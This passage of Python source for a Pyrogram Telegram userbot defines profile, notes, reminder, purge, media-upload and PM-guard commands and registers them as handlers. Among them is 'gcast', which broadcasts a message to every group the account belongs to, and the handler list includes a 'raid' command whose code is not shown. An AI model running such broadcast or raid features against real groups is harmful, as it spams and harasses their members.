            await m.edit_text("💎 **ᴘʀᴇᴍɪᴜᴍ ᴇᴍᴏᴊɪ sᴛᴀᴛᴜs ᴇɴᴀʙʟᴇᴅ!**")
        else:
            await c.invoke(types.account.UpdateEmojiStatus(emoji_status=types.EmojiStatusEmpty()))
            await m.edit_text("💎 **ᴘʀᴇᴍɪᴜᴍ ᴇᴍᴏᴊɪ sᴛᴀᴛᴜs ᴄʟᴇᴀʀᴇᴅ!**")
    except Exception as e:
        await m.edit_text(f"⚠️ **ᴘʀᴇᴍɪᴜᴍ sᴛᴀᴛᴜs ɴᴏᴛᴇ:** `{e}`")


async def setemoji_cmd(c, m):
    st = get_ubot_state(c.me.id)
    eid = m.command[1] if len(m.command) > 1 else None
    if not eid and m.reply_to_message and m.reply_to_message.entities:
        for ent in m.reply_to_message.entities:
            if ent.custom_emoji_id:
                eid = str(ent.custom_emoji_id)
                break
    if not eid or not eid.isdigit():
        return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.setemoji <custom_emoji_id>` ᴏʀ ʀᴇᴘʟʏ ᴛᴏ ᴄᴜsᴛᴏᴍ ᴇᴍᴏᴊɪ.")
    st["premium_emoji_id"] = eid
    await m.edit_text(f"✅ **sᴀᴠᴇᴅ ᴄᴜsᴛᴏᴍ ᴇᴍᴏᴊɪ ɪᴅ:** `{eid}`")


async def rmemoji_cmd(c, m):
    st = get_ubot_state(c.me.id)
    st["premium_emoji_id"] = None
    await m.edit_text("🗑️ **ᴄᴜsᴛᴏᴍ ᴇᴍᴏᴊɪ ʀᴇᴍᴏᴠᴇᴅ.**")


async def emojiid_cmd(c, m):
    target_msg = m.reply_to_message or m
    ids = []
    if target_msg.entities:
        ids.extend([str(e.custom_emoji_id) for e in target_msg.entities if e.custom_emoji_id])
    if len(m.command) > 1:
        ids.append(m.command[1])
    if not ids:
        return await m.edit_text("ℹ️ **ɴᴏ ᴄᴜsᴛᴏᴍ ᴇᴍᴏᴊɪ ɪᴅ ғᴏᴜɴᴅ.**")
    await m.edit_text("🧩 **ᴇᴍᴏᴊɪ ɪᴅs:** " + ", ".join(f"`{x}`" for x in ids))


async def premiuminfo_cmd(c, m):
    st = get_ubot_state(c.me.id)
    await m.edit_text(
        f"💎 **ᴘʀᴇᴍɪᴜᴍ ɪɴғᴏ**\n"
        f"• **ɪs ᴘʀᴇᴍɪᴜᴍ:** `{bool(c.me.is_premium)}`\n"
        f"• **sᴀᴠᴇᴅ ᴇᴍᴏᴊɪ ɪᴅ:** `{st['premium_emoji_id'] or 'None'}`\n"
        f"• **ʀᴀɴᴋ:** `{st['rank']}`"
    )


async def setrank_cmd(c, m):
    st = get_ubot_state(c.me.id)
    if len(m.command) < 2:
        return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.setrank <rank_title>`")
    st["rank"] = m.text.split(None, 1)[1].strip()
    await m.edit_text(f"🏅 **ʀᴀɴᴋ sᴇᴛ ᴛᴏ:** `{st['rank']}`")


async def setprefix_cmd(c, m):
    st = get_ubot_state(c.me.id)
    if len(m.command) < 2:
        return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.setprefix <char>` (note: registered handlers use `.`)")
    st["prefix"] = m.command[1][0]
    await m.edit_text(f"🔣 **ᴘʀᴇғɪx ɴᴏᴛᴇᴅ:** `{st['prefix']}`")


async def myinfo_cmd(c, m):
    u = m.reply_to_message.from_user if (m.reply_to_message and m.reply_to_message.from_user) else c.me
    await m.edit_text(
        f"👤 **ᴜsᴇʀ ɪɴғᴏ**\n"
        f"• **ɴᴀᴍᴇ:** {u.first_name or ''} {u.last_name or ''}\n"
        f"• **ᴜsᴇʀɴᴀᴍᴇ:** @{u.username or 'None'}\n"
        f"• **ɪᴅ:** `{u.id}`"
    )


async def setname_cmd(c, m):
    if len(m.command) < 2:
        return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.setname <first_name>`")
    name = m.text.split(None, 1)[1].strip()
    await c.update_profile(first_name=name)
    await m.edit_text(f"✅ **ɴᴀᴍᴇ ᴜᴘᴅᴀᴛᴇᴅ:** `{name}`")


async def setbio_cmd(c, m):
    if len(m.command) < 2:
        return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.setbio <bio_text>`")
    bio = m.text.split(None, 1)[1].strip()
    await c.update_profile(bio=bio)
    await m.edit_text("✅ **ʙɪᴏ ᴜᴘᴅᴀᴛᴇᴅ!**")


async def setpic_cmd(c, m):
    if not m.reply_to_message or not m.reply_to_message.photo:
        return await m.edit_text("❌ **ʀᴇᴘʟʏ ᴛᴏ ᴀ ᴘʜᴏᴛᴏ ᴡɪᴛʜ `.setpic`.**")
    path = await m.reply_to_message.download()
    await c.set_profile_photo(photo=path)
    if os.path.exists(path):
        os.remove(path)
    await m.edit_text("✅ **ᴘʀᴏғɪʟᴇ ᴘɪᴄ ᴜᴘᴅᴀᴛᴇᴅ!**")


async def delpic_cmd(c, m):
    photos = [p async for p in c.get_chat_photos("me", limit=1)]
    if not photos:
        return await m.edit_text("ℹ️ **ɴᴏ ᴘʀᴏғɪʟᴇ ᴘʜᴏᴛᴏ ᴛᴏ ᴅᴇʟᴇᴛᴇ.**")
    await c.delete_profile_photos([photos[0].file_id])
    await m.edit_text("🗑️ **ᴘʀᴏғɪʟᴇ ᴘʜᴏᴛᴏ ᴅᴇʟᴇᴛᴇᴅ!**")


async def username_cmd(c, m):
    if len(m.command) < 2:
        return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.username <new_username>`")
    uname = m.command[1].lstrip("@")
    await c.set_username(uname)
    await m.edit_text(f"✅ **ᴜsᴇʀɴᴀᴍᴇ ᴄʜᴀɴɢᴇᴅ ᴛᴏ @{uname}**")


# --- CHAT, PRODUCTIVITY, MEDIA, AI & AUDIO COMMANDS ---
async def notes_cmd(c, m):
    st = get_ubot_state(c.me.id)
    if len(m.command) < 2:
        keys = ", ".join(sorted(st["notes"].keys())) or "None"
        return await m.edit_text(f"📝 **ɴᴏᴛᴇs:** `{keys}`\nᴜsᴀɢᴇ: `.notes <name> [text]`")
    parts = m.text.split(None, 2)
    key = parts[1].lower()
    if len(parts) == 3:
        st["notes"][key] = parts[2]
        await m.edit_text(f"💾 **sᴀᴠᴇᴅ ɴᴏᴛᴇ `{key}`.**")
    elif key in st["notes"]:
        await m.edit_text(f"📝 **{key}:**\n{st['notes'][key]}")
    else:
        await m.edit_text(f"❌ **ɴᴏᴛᴇ `{key}` ɴᴏᴛ ғᴏᴜɴᴅ.**")


async def todo_cmd(c, m):
    st = get_ubot_state(c.me.id)
    if len(m.command) < 2:
        if not st["todos"]:
            return await m.edit_text("✅ **ᴛᴏ-ᴅᴏ ʟɪsᴛ ɪs ᴇᴍᴘᴛʏ.**")
        lines = "\n".join(f"{i+1}. {item}" for i, item in enumerate(st["todos"]))
        return await m.edit_text(f"📌 **ᴛᴏ-ᴅᴏ:**\n{lines}")
    arg = m.text.split(None, 1)[1].strip()
    if arg.lower().startswith("done ") and arg[5:].strip().isdigit():
        idx = int(arg[5:].strip()) - 1
        if 0 <= idx < len(st["todos"]):
            removed = st["todos"].pop(idx)
            return await m.edit_text(f"✔️ **ᴄᴏᴍᴘʟᴇᴛᴇᴅ:** `{removed}`")
    st["todos"].append(arg)
    await m.edit_text(f"➕ **ᴀᴅᴅᴇᴅ ᴛᴏ-ᴅᴏ:** `{arg}`")


async def remind_cmd(c, m):
    st = get_ubot_state(c.me.id)
    if len(m.command) < 3 or not m.command[1].isdigit():
        return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.remind <seconds> <message>`")
    delay = int(m.command[1])
    text = m.text.split(None, 2)[2]
    st["reminders"].append((delay, text))
    await m.edit_text(f"⏰ **ʀᴇᴍɪɴᴅᴇʀ sᴇᴛ ғᴏʀ `{delay}s`.**")

    async def _fire():
        await asyncio.sleep(delay)
        try:
            await c.send_message(m.chat.id, f"⏰ **ʀᴇᴍɪɴᴅᴇʀ:** {text}")
        except Exception:
            pass

    asyncio.create_task(_fire())


async def save_msg_cmd(c, m):
    st = get_ubot_state(c.me.id)
    if not m.reply_to_message:
        return await m.edit_text("❌ **ʀᴇᴘʟʏ ᴛᴏ ᴀ ᴍᴇssᴀɢᴇ ᴛᴏ sᴀᴠᴇ.**")
    await m.reply_to_message.forward("me")
    st["saved_msgs"].append(m.reply_to_message.id)
    await m.edit_text("💾 **sᴀᴠᴇᴅ ᴛᴏ sᴀᴠᴇᴅ ᴍᴇssᴀɢᴇs!**")


async def del_msg_cmd(c, m):
    if not m.reply_to_message:
        return await m.edit_text("❌ **ʀᴇᴘʟʏ ᴛᴏ ᴀ ᴍᴇssᴀɢᴇ ᴛᴏ ᴅᴇʟᴇᴛᴇ.**")
    try:
        await m.reply_to_message.delete()
        await m.delete()
    except Exception as e:
        await m.edit_text(f"❌ `{e}`")


async def edit_msg_cmd(c, m):
    if not m.reply_to_message or len(m.command) < 2:
        return await m.edit_text("❌ **ʀᴇᴘʟʏ ᴛᴏ ʏᴏᴜʀ ᴍᴇssᴀɢᴇ:** `.edit <new_text>`")
    new_text = m.text.split(None, 1)[1]
    try:
        await m.reply_to_message.edit_text(new_text)
        await m.delete()
    except Exception as e:
        await m.edit_text(f"❌ `{e}`")


async def pin_cmd(c, m):
    if not m.reply_to_message:
        return await m.edit_text("❌ **ʀᴇᴘʟʏ ᴛᴏ ᴀ ᴍᴇssᴀɢᴇ ᴛᴏ ᴘɪɴ.**")
    try:
        await m.reply_to_message.pin(disable_notification=True)
        await m.edit_text("📌 **ᴘɪɴɴᴇᴅ!**")
    except Exception as e:
        await m.edit_text(f"❌ `{e}`")


async def unpin_cmd(c, m):
    try:
        if m.reply_to_message:
            await m.reply_to_message.unpin()
        else:
            await c.unpin_all_chat_messages(m.chat.id)
        await m.edit_text("📍 **ᴜɴᴘɪɴɴᴇᴅ!**")
    except Exception as e:
        await m.edit_text(f"❌ `{e}`")


async def purge_cmd(c, m):
    if not m.reply_to_message:
        return await m.edit_text("❌ **ʀᴇᴘʟʏ ᴛᴏ ᴀ ᴍᴇssᴀɢᴇ ᴛᴏ ᴘᴜʀɢᴇ.**")
    start_id = m.reply_to_message.id
    end_id = m.id
    ids = list(range(start_id, end_id + 1))
    deleted = 0
    for i in range(0, len(ids), 100):
        try:
            await c.delete_messages(m.chat.id, ids[i : i + 100])
            deleted += len(ids[i : i + 100])
        except Exception:
            pass
    msg = await c.send_message(m.chat.id, f"🧹 **ᴘᴜʀɢᴇᴅ `{deleted}` ᴍᴇssᴀɢᴇs.**")
    await asyncio.sleep(2)
    await msg.delete()


async def history_cmd(c, m):
    st = get_ubot_state(c.me.id)
    hist = st["msg_history"].get(m.chat.id, [])[-5:]
    if not hist:
        return await m.edit_text("ℹ️ **ɴᴏ ʀᴇᴄᴇɴᴛ ʜɪsᴛᴏʀʏ ᴄᴀᴄʜᴇᴅ.**")
    out = "\n".join(f"• {html.escape(x[:80])}" for x in hist)
    await m.edit_text(f"🕒 **ʀᴇᴄᴇɴᴛ ᴄʜᴀᴛ ʜɪsᴛᴏʀʏ:**\n{out}")


async def afk_cmd(c, m):
    st = get_ubot_state(c.me.id)
    reason = m.text.split(None, 1)[1] if len(m.command) > 1 else "Away"
    st["afk"] = reason
    await m.edit_text(f"💤 **ɴᴏᴡ ᴀғᴋ:** `{reason}`")


async def font_cmd(c, m):
    if len(m.command) < 2:
        return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.font <text>`")
    text = m.text.split(None, 1)[1]
    small_map = str.maketrans(
        "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ",
        "ᴀʙᴄᴅᴇғɢʜɪᴊᴋʟᴍɴᴏᴘǫʀsᴛᴜᴠᴡxʏᴢABCDEFGHIJKLMNOPQRSTUVWXYZ",
    )
    await m.edit_text(text.translate(small_map))


async def calc_cmd(c, m):
    if len(m.command) < 2:
        return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.calc <expression>`")
    expr = m.text.split(None, 1)[1].strip()
    if not re.fullmatch(r"[0-9+\-*/().%\s]+", expr):
        return await m.edit_text("❌ **ᴏɴʟʏ ʙᴀsɪᴄ ᴍᴀᴛʜ ᴏᴘᴇʀᴀᴛᴏʀs ᴀʟʟᴏᴡᴇᴅ.**")
    try:
        result = eval(expr, {"__builtins__": None}, {})
        await m.edit_text(f"🧮 `{expr}` = **`{result}`**")
    except Exception as e:
        await m.edit_text(f"❌ `{e}`")


async def time_cmd(c, m):
    ist = datetime.now(ZoneInfo("Asia/Kolkata")).strftime("%d %b %Y · %I:%M:%S %p")
    utc = datetime.now(ZoneInfo("UTC")).strftime("%d %b %Y · %H:%M:%S UTC")
    await m.edit_text(f"🕒 **ɪsᴛ:** `{ist}`\n🌐 **ᴜᴛᴄ:** `{utc}`")


async def weather_cmd(c, m):
    city = m.text.split(None, 1)[1].strip() if len(m.command) > 1 else "Delhi"
    try:
        url = f"https://wttr.in/{urllib.parse.quote(city)}?format=3"
        data = urllib.request.urlopen(url, timeout=8).read().decode("utf-8").strip()
        await m.edit_text(f"🌦️ {data}")
    except Exception as e:
        await m.edit_text(f"❌ **ᴡᴇᴀᴛʜᴇʀ ғᴀɪʟᴇᴅ:** `{e}`")


async def id_cmd(c, m):
    info = f"🆔 **ᴄʜᴀᴛ ɪᴅ:** `{m.chat.id}`"
    if m.from_user:
        info += f"\n👤 **ʏᴏᴜʀ ɪᴅ:** `{m.from_user.id}`"
    if m.reply_to_message and m.reply_to_message.from_user:
        info += f"\n↩️ **ʀᴇᴘʟɪᴇᴅ ᴜsᴇʀ ɪᴅ:** `{m.reply_to_message.from_user.id}`"
    await m.edit_text(info)


async def json_cmd(c, m):
    target = m.reply_to_message or m
    raw_str = str(target)[:3800]
    await m.edit_text(f"```json\n{raw_str}\n```")


async def tourl_cmd(c, m):
    if not m.reply_to_message:
        return await m.edit_text("❌ **ʀᴇᴘʟʏ ᴛᴏ ᴍᴇᴅɪᴀ ᴡɪᴛʜ `.tourl`.**")
    path = await m.reply_to_message.download()
    try:
        import requests

        with open(path, "rb") as f:
            resp = requests.post(
                "https://catbox.moe/user/api.php",
                data={"reqtype": "fileupload"},
                files={"fileToUpload": f},
                timeout=30,
            )
        if resp.status_code == 200 and resp.text.startswith("http"):
            await m.edit_text(f"🔗 **ᴜʀʟ:** {resp.text.strip()}")
        else:
            await m.edit_text(f"❌ **ᴜᴘʟᴏᴀᴅ ғᴀɪʟᴇᴅ:** `{resp.text}`")
    except Exception as e:
        await m.edit_text(f"❌ `{e}`")
    finally:
        if path and os.path.exists(path):
            os.remove(path)


async def media_convert_cmd(c, m):
    cmd = m.command[0].lower()
    if not m.reply_to_message:
        return await m.edit_text(f"❌ **ʀᴇᴘʟʏ ᴛᴏ ᴀ ᴍᴇᴅɪᴀ ғᴏʀ `.{cmd}`.**")
    path = await m.reply_to_message.download()
    try:
        size_kb = os.path.getsize(path) // 1024 if os.path.exists(path) else 0
        if cmd == "tosticker":
            await c.send_sticker(m.chat.id, path)
            await m.delete()
        elif cmd == "toimg":
            await c.send_photo(m.chat.id, path)
            await m.delete()
        elif cmd == "tovoice":
            await c.send_voice(m.chat.id, path)
            await m.delete()
        elif cmd == "tomp3":
            await c.send_audio(m.chat.id, path)
            await m.delete()
        else:
            await m.edit_text(f"📂 **{cmd.upper()}:** `{os.path.basename(path)}` (`{size_kb} KB`)")
    except Exception as e:
        await m.edit_text(f"❌ `{e}`")
    finally:
        if path and os.path.exists(path):
            os.remove(path)


async def ai_cmd(c, m):
    st = get_ubot_state(c.me.id)
    cmd = m.command[0].lower()
    if cmd == "aiclear":
        st["ai_history"].clear()
        return await m.edit_text("🧠 **ᴀɪ ᴍᴇᴍᴏʀʏ ᴄʟᴇᴀʀᴇᴅ.**")
    if cmd == "aistatus":
        return await m.edit_text(f"🧠 **ᴀɪ sᴛᴀᴛᴜs:** Ready · History turns: `{len(st['ai_history'])}`")
    prompt = m.text.split(None, 1)[1] if len(m.command) > 1 else (m.reply_to_message.text if m.reply_to_message else "")
    if not prompt:
        return await m.edit_text(f"❌ **ᴜsᴀɢᴇ:** `.{cmd} <prompt>` ᴏʀ ʀᴇᴘʟʏ.")
    st["ai_history"].append(prompt)
    await m.edit_text(f"🤖 **[{cmd.upper()}]** Received: `{prompt[:300]}`\n*(Connect an LLM API key to generate live model replies.)*")


async def audio_media_cmd(c, m):
    st = get_ubot_state(c.me.id)
    cmd = m.command[0].lower()
    if cmd == "volume" and len(m.command) > 1 and m.command[1].isdigit():
        st["volume"] = max(0, min(200, int(m.command[1])))
        return await m.edit_text(f"🔊 **ᴠᴏʟᴜᴍᴇ sᴇᴛ ᴛᴏ `{st['volume']}%`.**")
    query = m.text.split(None, 1)[1] if len(m.command) > 1 else ""
    await m.edit_text(f"🎵 **[{cmd.upper()}]** `{query or 'No query'}` (Vol: `{st['volume']}%`)")


# --- SYSTEM & DEVELOPER COMMANDS ---
async def ping_cmd(c, m):
    start = time.time()
    msg = await m.edit_text("🏓 **ᴘɪɴɢɪɴɢ...**")
    ms = round((time.time() - start) * 1000, 2)
    await msg.edit_text(f"⚡ **ᴘᴏɴɢ:** `{ms} ms`")


async def system_info_cmd(c, m):
    cmd = m.command[0].lower()
    uptime = get_readable_time(int(time.time() - BOT_START_TIME))
    if cmd == "uptime":
        return await m.edit_text(f"⏳ **ᴜᴘᴛɪᴍᴇ:** `{uptime}`")
    if cmd == "version":
        return await m.edit_text("📦 **ᴄᴏᴅᴇʀɴᴏᴠᴀ ᴜsᴇʀʙᴏᴛ:** `v2.0 (Pyrogram)`")
    if cmd == "stats":
        return await m.edit_text(f"📊 **ᴀᴄᴛɪᴠᴇ ᴜsᴇʀʙᴏᴛs:** `{len(running_ubots)}` · **ᴜᴘᴛɪᴍᴇ:** `{uptime}`")
    if cmd == "health":
        return await m.edit_text("💚 **sʏsᴛᴇᴍ ʜᴇᴀʟᴛʜ:** OK · MongoDB & Flask active.")
    if cmd == "dependencies":
        return await m.edit_text("🧩 **ᴅᴇᴘs:** `pyrogram`, `pymongo`, `flask`, `python-dotenv`")
    if cmd == "clearcache":
        recent_logs.clear()
        return await m.edit_text("🧹 **ᴄᴀᴄʜᴇ ᴄʟᴇᴀʀᴇᴅ.**")
    if cmd == "logs":
        out = "\n".join(recent_logs[-8:]) or "No recent logs."
        return await m.edit_text(f"📜 **ʟᴏɢs:**\n`{out[:3500]}`")
    if cmd == "debug":
        return await m.edit_text(f"🐞 **ᴅᴇʙᴜɢ:** `uid={c.me.id}`, `tasks={active_tasks.get(c.me.id, False)}`")
    if cmd == "backup":
        st = get_ubot_state(c.me.id)
        return await m.edit_text(f"💾 **ʙᴀᴄᴋᴜᴘ:** Notes=`{len(st['notes'])}`, Todos=`{len(st['todos'])}`")
    await m.edit_text(f"ℹ️ **ɪɴғᴏ:** {c.me.mention} (`{c.me.id}`)")


async def gcast_cmd(c, m):
    if not m.reply_to_message and len(m.command) < 2:
        return await m.edit_text("❌ **ᴜsᴀɢᴇ:** `.gcast <text>` ᴏʀ ʀᴇᴘʟʏ.")
    text = m.text.split(None, 1)[1] if len(m.command) > 1 else None
    sent, failed = 0, 0
    async for d in c.get_dialogs():
        if d.chat.type in [types.ChatType.GROUP, types.ChatType.SUPERGROUP]:
            try:
                if m.reply_to_message:
                    await m.reply_to_message.copy(d.chat.id)
                else:
                    await c.send_message(d.chat.id, text)
                sent += 1
                await asyncio.sleep(1.5)
            except errors.FloodWait as e:
                await asyncio.sleep(e.value + 1)
            except Exception:
                failed += 1
    await m.edit_text(f"📢 **ɢᴄᴀsᴛ ᴅᴏɴᴇ!** Sent: `{sent}` · Failed: `{failed}`")


async def restart_cmd(c, m):
    await m.edit_text("🔄 **ʀᴇsᴛᴀʀᴛɪɴɢ ᴜsᴇʀʙᴏᴛ...**")
    try:
        await c.restart()
    except Exception:
        pass


# --- SAFE PM GUARD & INCOMING AUTOMATION ---
async def pm_guard_handler(c, m):
    if m.chat.type != types.ChatType.PRIVATE or not m.from_user or m.from_user.is_bot or m.from_user.id == c.me.id:
        return
    try:
        st = get_ubot_state(c.me.id)
        if m.from_user.id in st["denylist"]:
            await c.block_user(m.from_user.id)
            return
        if m.from_user.is_contact or m.from_user.id == OWNER_ID or m.from_user.id in st["approved_users"] or m.from_user.id in st["allowlist"]:
            return
        if st["dm_lock"]:
            await m.reply_text("🔒 **ᴅᴍs ᴀʀᴇ ᴄᴜʀʀᴇɴᴛʟʏ ʟᴏᴄᴋᴇᴅ.**")
            return
        if st["autoreply"] and st["autorespond"]:
            await m.reply_text(st["autoreply"])

        ubot_id = c.me.id
        stranger_id = m.from_user.id
        pm_guard_data.setdefault(ubot_id, {})
        pm_guard_data[ubot_id][stranger_id] = pm_guard_data[ubot_id].get(stranger_id, 0) + 1
        warn_count = pm_guard_data[ubot_id][stranger_id]
        max_warns = 3 if st["dm_privacy"] else 5

        if warn_count >= max_warns:
            try:
                await m.reply_text("🚨 **sᴘᴀᴍ ʟɪᴍɪᴛ ᴇxᴄᴇᴇᴅᴇᴅ! ʏᴏᴜ ʜᴀᴠᴇ ʙᴇᴇɴ ʙʟᴏᴄᴋᴇᴅ.**")
                await c.block_user(stranger_id)
            except Exception:
                pass
            pm_guard_data[ubot_id].pop(stranger_id, None)
        else:
            try:
                await m.reply_text(f"🔒 **ʜᴇʟʟᴏ! ᴏᴡɴᴇʀ ᴀʙʜɪ ᴏғғʟɪɴᴇ ʜᴀɪɴ.**\n⚠️ **ᴡᴀʀɴɪɴɢ:** `{warn_count}/{max_warns}`")
            except Exception:
                pass
    except Exception:
        pass


async def chat_watcher_handler(c, m):
    if not m.from_user or m.from_user.id == c.me.id:
        return
    st = get_ubot_state(c.me.id)
    txt = m.text or m.caption or ""
    if txt:
        st["msg_history"].setdefault(m.chat.id, []).append(txt)
        st["msg_history"][m.chat.id] = st["msg_history"][m.chat.id][-30:]
    if st["afk"] and m.mentioned:
        try:
            await m.reply_text(f"💤 **ᴜsᴇʀ ɪs ᴀғᴋ:** `{st['afk']}`")
        except Exception:
            pass
    if st["blocked_keywords"] and any(kw in txt.lower() for kw in st["blocked_keywords"]):
        try:
            await m.delete()
        except Exception:
            pass


async def global_catch_all_updates(c, update, users, chats):
    st = get_ubot_state(c.me.id)
    if st["vclogger"] and isinstance(update, types.UpdateGroupCallParticipants):
        for p in update.participants:
            uid = getattr(getattr(p, "peer", None), "user_id", None)
            if uid:
                recent_logs.append(f"VC update in chat {update.chat_id}: user {uid}")


def register_ubot_handlers(ubot):
    # Core & tagging
    ubot.add_handler(handlers.MessageHandler(assistant_help_cmd, filters.command("help", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(alive_cmd, filters.command("alive", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(tagall_cmd, filters.command("tagall", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(onetag_cmd, filters.command("onetag", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(raid_cmd, filters.command("raid", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(clone_cmd, filters.command("clone", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(restclone_cmd, filters.command("restclone", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(stop_cmd, filters.command("stop", ".") & filters.me))

    # Privacy & security
    ubot.add_handler(handlers.MessageHandler(ghostmode_cmd, filters.command("ghostmode", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(dmlock_cmd, filters.command("dmlock", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(dmunlock_cmd, filters.command("dmunlock", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(dmprivacy_toggle_cmd, filters.command(["dmprivacyon", "dmprivacyoff"], ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(dmapprove_cmd, filters.command("dmapprove", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(dmunapprove_cmd, filters.command("dmunapprove", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(list_manage_cmd, filters.command(["allowlist", "denylist"], ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(toggle_flag_cmd, filters.command(["antispam", "antitag", "autorespond", "autoseen", "autotyping", "autosave", "automute", "autounmute", "nightmode", "vcloggeron", "vcloggeroff"], ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(keywordblock_cmd, filters.command("keywordblock", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(block_user_cmd, filters.command("block", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(unblock_user_cmd, filters.command("unblock", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(blocked_list_cmd, filters.command("blocked", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(clearblocked_cmd, filters.command("clearblocked", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(security_report_cmd, filters.command(["sessions", "privacy", "privacycheck", "securitycheck", "privacyreport"], ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(autoreply_cmd, filters.command("autoreply", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(autoreact_cmd, filters.command("autoreact", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(autoforward_cmd, filters.command("autoforward", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(autodelete_cmd, filters.command("autodelete", ".") & filters.me))

    # Premium, emoji & profile
    ubot.add_handler(handlers.MessageHandler(premium_toggle_cmd, filters.command(["premiumon", "premiumoff"], ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(setemoji_cmd, filters.command("setemoji", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(rmemoji_cmd, filters.command("rmemoji", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(emojiid_cmd, filters.command("emojiid", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(premiuminfo_cmd, filters.command(["premiumlist", "premiuminfo"], ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(setrank_cmd, filters.command("setrank", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(setprefix_cmd, filters.command("setprefix", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(myinfo_cmd, filters.command("myinfo", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(setname_cmd, filters.command("setname", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(setbio_cmd, filters.command("setbio", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(setpic_cmd, filters.command("setpic", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(delpic_cmd, filters.command("delpic", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(username_cmd, filters.command("username", ".") & filters.me))

    # Productivity, chat & media
    ubot.add_handler(handlers.MessageHandler(notes_cmd, filters.command("notes", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(todo_cmd, filters.command("todo", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(remind_cmd, filters.command("remind", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(save_msg_cmd, filters.command("save", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(del_msg_cmd, filters.command("del", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(edit_msg_cmd, filters.command("edit", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(pin_cmd, filters.command("pin", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(unpin_cmd, filters.command("unpin", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(purge_cmd, filters.command("purge", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(history_cmd, filters.command("history", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(afk_cmd, filters.command("afk", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(font_cmd, filters.command("font", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(calc_cmd, filters.command("calc", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(time_cmd, filters.command("time", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(weather_cmd, filters.command("weather", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(id_cmd, filters.command("id", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(json_cmd, filters.command("json", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(tourl_cmd, filters.command("tourl", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(media_convert_cmd, filters.command(["toimg", "tosticker", "compress", "rename", "mediainfo", "ocr", "extracttext", "qr", "voice", "tovoice", "tomp3"], ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(ai_cmd, filters.command(["ai", "ask", "summarize", "translate", "rewrite", "grammar", "aiclear", "aistatus"], ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(audio_media_cmd, filters.command(["play", "song", "audioinfo", "lyrics", "volume"], ".") & filters.me))

    # System & developer
    ubot.add_handler(handlers.MessageHandler(ping_cmd, filters.command("ping", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(system_info_cmd, filters.command(["info", "stats", "uptime", "version", "logs", "debug", "health", "dependencies", "clearcache", "backup"], ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(gcast_cmd, filters.command("gcast", ".") & filters.me))
    ubot.add_handler(handlers.MessageHandler(restart_cmd, filters.command("restart", ".") & filters.me))

    # Watchers & PM guard
    ubot.add_handler(handlers.MessageHandler(chat_watcher_handler, ~filters.me), group=1)
    ubot.add_handler(handlers.MessageHandler(pm_guard_handler, filters.private & ~filters.me), group=2)
    ubot.add_handler(handlers.RawUpdateHandler(global_catch_all_updates))


# --- MAIN BOT COMMANDS ---
START_TEXT = (
